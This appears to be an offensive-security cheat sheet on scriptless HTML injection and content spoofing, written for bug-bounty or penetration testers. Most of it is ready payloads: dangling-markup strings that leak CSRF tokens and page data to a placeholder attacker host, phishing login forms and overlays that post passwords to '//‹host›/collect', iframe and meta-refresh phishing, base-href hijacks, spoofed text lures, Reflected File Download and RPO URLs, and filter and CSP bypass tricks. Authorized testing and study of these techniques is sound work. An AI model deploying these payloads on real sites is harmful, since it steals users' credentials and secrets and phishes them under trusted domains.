# HTML Injection & Content Spoofing (scriptless)

You can inject HTML markup but **not execute script** — handlers are stripped, a
sanitizer removes `on*`/`<script>`, or CSP blocks inline JS. That is still a bug.
Inert markup can exfiltrate secrets, phish in the real origin, repoint resource
loads, and spoof content. This is the scriptless half of the `innerHTML` /
reflection surface that `../xss` leaves on the table.

Legend: `‹…›` placeholder · `▸` technique · `⚑` gotcha · `★` high-signal. Replace
`//‹host›` with your own collaborator; demo on your own test account.

---

## 0. Confirm you have scriptless injection (not XSS, not nothing)

Send `zqx9j<b>BOLD</b>"'<>` and read the **raw** response + rendered DOM:
- `<b>` renders bold, `<img onerror>` does **not** fire → **scriptless HTML
  injection** (this file). Cause: CSP `script-src`, or sanitizer stripping
  handlers but allowing tags/attrs.
- Only the literal text `zqx9j...` appears (all `<>` encoded) → **content/text
  spoofing** only (§ content spoofing below).
- `onerror` fires → XSS, go to `../xss`.

⚑ Test *which tags/attributes* survive the filter: `<a href>`, `<img src>`,
`<form>`, `<iframe>`, `<base>`, `<meta>`, `<style>`, `<link>`, `<input>`,
`<button>`, `<object>`, `<svg>`. Each unlocks a different technique below.

---

## 1. Dangling-markup injection (token/data exfiltration) ★

The marquee scriptless technique. An **unterminated** attribute value (`src`,
`href`, `background`, `action`, `style`) swallows everything after the injection
point — up to the next matching quote — and sends it to your host when the
resource loads. That "everything" can include a **CSRF token, PII, or secret**
sitting later in the HTML.

```html
<!-- injected at a point BEFORE a hidden CSRF token in the page source -->
<img src='//‹host›/leak?
<!-- browser requests //‹host›/leak?...<everything up to next '>...  -->
```
Variants when single-quote is filtered or the following markup uses `"`:
```html
<img src="//‹host›/leak?
<img src=//‹host›/leak?          <!-- unquoted: stops at next whitespace/quote -->
<link rel=stylesheet href='//‹host›/leak?
<table background='//‹host›/leak?
<base href='//‹host›/leak?        <!-- combines with base hijack, §4 -->
```
**Without needing a close-quote**, use a form that captures to a name/param:
```html
<form action='//‹host›/leak'><input name='x' value='
<!-- the page's following markup becomes the value until the next quote; submit via §3 or a dangling button -->
```

⚑ **Chrome mitigation:** Chrome refuses to request URLs in tags like `<img>`
whose value contains **raw `<` or newline**, blunting many `<img src=` leaks. Use
tags/sinks that still fire, or the **`<base target>` / dangling-iframe** variants
(PortSwigger: "Evading CSP with DOM-based dangling markup", "Bypassing CSP with
dangling iframes" — the iframe variant worked against Chrome ≥97 and can fire
without a click even when `img-src` is removed).
[PortSwigger: dangling markup basics](https://portswigger.net/web-security/cross-site-scripting/dangling-markup) ·
[PortSwigger research: dangling iframes](https://portswigger.net/research/bypassing-csp-with-dangling-iframes).

⚑ **CSP interaction:** dangling markup bypasses `script-src`-only policies
because it is pure markup. To exfiltrate to your host you need the loading
directive (`img-src`/`style-src`/`connect-src`/`form-action`) to permit it; a
`default-src 'none'` with locked resource directives blocks the fetch. `<base
target>` + a user click is the known evasion of the tight case (§4).

---

## 2. Injected phishing `<form>` / credential overlay ★

Inject a login/payment form that posts to **your** host, rendered inside the real
origin (correct cert, correct URL in the bar — no browser warning). High-impact
phishing because the victim has every reason to trust it.

```html
<form action='//‹host›/collect' method='POST'>
  <h2>Your session expired. Please sign in again.</h2>
  <input name='user' placeholder='Email'>
  <input name='pass' type='password' placeholder='Password'>
  <button>Sign in</button>
</form>
```
Full-page overlay (covers the real UI) when CSS injection is also available or a
`style` attribute survives:
```html
<div style='position:fixed;inset:0;z-index:99999;background:#fff;padding:3em'>
  <form action='//‹host›/collect' method='POST'>…</form>
</div>
```
⚑ If `method`/`action` are filtered but `<form>` is allowed, hijack an **existing**
form with a dangling `<form action=...>` *before* the real form, or clobber its
`action` via a `<base>` (§4). See `../clickjacking` when you can only frame, not
inject.

---

## 3. Injected `<iframe>` phishing / content injection

Frame attacker content inside the trusted page, or load an in-origin page with an
attacker-controlled query to render spoofed content.

```html
<iframe src='//‹host›/fake-login' style='position:fixed;inset:0;width:100%;height:100%;border:0'></iframe>
<iframe srcdoc='<form action=//‹host›/c><input name=p type=password><button>Login</button></form>'></iframe>
```
⚑ `srcdoc` is a nested HTML document and does **not** execute parent-blocked JS
unless CSP allows it there; as scriptless phishing it still works. If `<iframe>`
is stripped, `<object data=...>` / `<embed>` sometimes survive.

---

## 4. `<base href>` / `<base target>` hijack ★

A single injected `<base>` element rewrites how the rest of the page resolves
**relative** URLs and where links open.

```html
<!-- repoint every later relative resource (scripts, CSS, links, forms) to your host -->
<base href='//‹host›/'>
<!-- now the page's own  <script src="app.js">  loads //‹host›/app.js  → scriptless → script if base-uri allows -->
```
⚑ Needs **`base-uri` absent** from CSP (a strict CSP sets `base-uri 'none'`). If a
later relative `<script src>` exists, this escalates scriptless injection into
**script execution** (then it's `../xss`; cross-ref §H5 there).

**`<base target>` for dangling-markup exfil** (the CSP-tight evasion): an injected
`<base target='…'>` with an open/unterminated `target` captures the markup that
follows (up to the next single quote) into the window *name*, which the
attacker's page reads after the victim clicks a link.
[PortSwigger research: evading CSP with DOM-based dangling markup](https://portswigger.net/research/evading-csp-with-dom-based-dangling-markup).
Mitigation that kills it: a **legitimate `<base>` placed before any injection
point** (first base wins).

---

## 5. Meta-refresh / forced navigation (scriptless redirect)

`<meta http-equiv=refresh>` navigates with no JS — survives strict `script-src`.

```html
<meta http-equiv='refresh' content='0;url=//‹host›/phish'>
<meta http-equiv='refresh' content='0;url=https://trusted.example/@‹host›'>   <!-- userinfo confusion, see ../open-redirect -->
```
⚑ A JS-URL in meta-refresh (`content='0;url=javascript:…'`) *is* XSS where it
fires (`../xss` B12); for this skill use it as a **scriptless open redirect /
phishing hop**. CSP `navigate-to`/`frame-ancestors` do not stop top-level
meta-refresh in most browsers.

---

## 6. Content / text spoofing (low, phishing aid)

All metacharacters are encoded — you can only inject **text**. Still useful:
inject fake error messages, fake support phone numbers, fake "transaction
confirmed", or misleading content attributed to the trusted site.

```
?error=Your account was locked. Call +1-555-ATTACKER to restore access.
?msg=Payment of $0.00 confirmed. To cancel, visit evil.example
```
▸ **Reflected text in an error/toast/banner** → social-engineering lure.
▸ **Hyperlink/markdown auto-linking** → if the renderer turns bare URLs or
`[text](url)` into links, you have link injection even without raw HTML (see `05`
link manipulation and `../xss` G7 for `javascript:` schemes).
⚑ Severity is **low** and often self-only; many programs mark it informational.
Report it when the spoofed content is *attributed to the brand* in a way that
enables credible phishing, and pair it with a navigation primitive (`05`).

---

## 7. Reflected File Download (RFD)

The victim clicks a link to a **trusted domain**, but the browser saves the
response as an attacker-named **executable**, which runs attacker-controlled
content with the trusted site's authority/trust.
[OWASP: Reflected File Download](https://wiki.owasp.org/index.php/Reflected_File_Download) ·
Oren Hafif, Black Hat EU 2014.

Three conditions (all required):
1. **Reflection** — attacker input is reflected in the response body (JSON/API
   endpoints are classic).
2. **Filename control** — the browser derives the download filename from the URL;
   append a path segment with an executable extension. Everything after a `;` in
   the path is not sent to the service but becomes the save filename.
   ```
   https://trusted.example/api/user;/setup.bat?callback=||calc||
   ```
3. **Permissive content-type / sniffing** — response served such that the browser
   downloads rather than renders (often needs `Content-Disposition` absent and a
   sniffable body).

⚑ Primarily a **Windows** issue (batch/HTA). Mitigations: `Content-Disposition:
attachment; filename=…` with a safe name, `X-Content-Type-Options: nosniff`, and
input sanitization (not just escaping). Medium severity; call out the trusted
origin + execution.

---

## 8. Relative Path Overwrite (RPO) / path-relative stylesheet import

Abuse how the browser resolves **relative** URLs so the page loads an
attacker-influenced resource — most often turning a reflection into **CSS
injection**. Classic "path-relative stylesheet import" (PRSSI): the page
references a stylesheet by a relative path; if the attacker can change the
effective base path (extra path segments, or a server that serves the same page
at a deeper URL), the relative `<link href="styles.css">` resolves to a location
whose content the attacker controls/reflects — the browser then parses the
reflected HTML page **as CSS** (CSS parsing is lax and ignores surrounding
markup), unlocking CSS injection (`04`).

```
# page at /app/page references  <link rel=stylesheet href="theme.css">
# attacker lures victim to:
https://trusted.example/app/page/                 → theme.css resolves to /app/page/theme.css
https://trusted.example/app/page/%2e%2e%2f...     → path confusion to a reflecting endpoint
# if /app/page/ returns the same HTML (with attacker CSS reflected), it is parsed as a stylesheet
```
⚑ Needs: a relative stylesheet reference, a server/framework that serves the page
under the manipulated path, no `X-Content-Type-Options: nosniff` on the
"stylesheet", and the doctype/quirks conditions for lax CSS parsing (legacy
`text/html`-as-CSS). Often low→medium; its real value is **bootstrapping CSS
exfiltration** under a CSP that blocks `<style>` but allows a same-origin
stylesheet. Full CSS payloads in `04`.

---

## Bypass / evasion (per this family)

- **Handler stripped but tags allowed** → pivot from XSS to the scriptless
  techniques above (dangling markup, form, base, meta).
- **Single-quote filtered** → use `"`-quoted or unquoted dangling values; use a
  `<form><input value=` capture instead of `<img src='`.
- **Chrome blocks raw `<` in `<img src>`** → `<base target>` + click variant, or
  dangling `<iframe>` (PortSwigger), or `<link>`/`<table background>` sinks.
- **`<base>`/`<meta>`/`<form>` blacklisted** → `<object data>`, `<embed>`, a
  `<link rel=prefetch/dns-prefetch>` for boolean exfil, or CSS `@import` (`04`).
- **CSP blocks your exfil host** → leak to a **same-origin** endpoint you can read
  (CSPT in `06`), or use a resource directive that *is* allowed (`font-src`,
  `connect-src`, `img-src` — check the policy).
- **Sanitizer (DOMPurify) in play** → namespace/mutation tricks are usually about
  regaining *script* (that's `../xss` `07`); for scriptless, confirm which inert
  tags/attrs the config still permits (`ALLOWED_TAGS`/`ALLOWED_ATTR`).
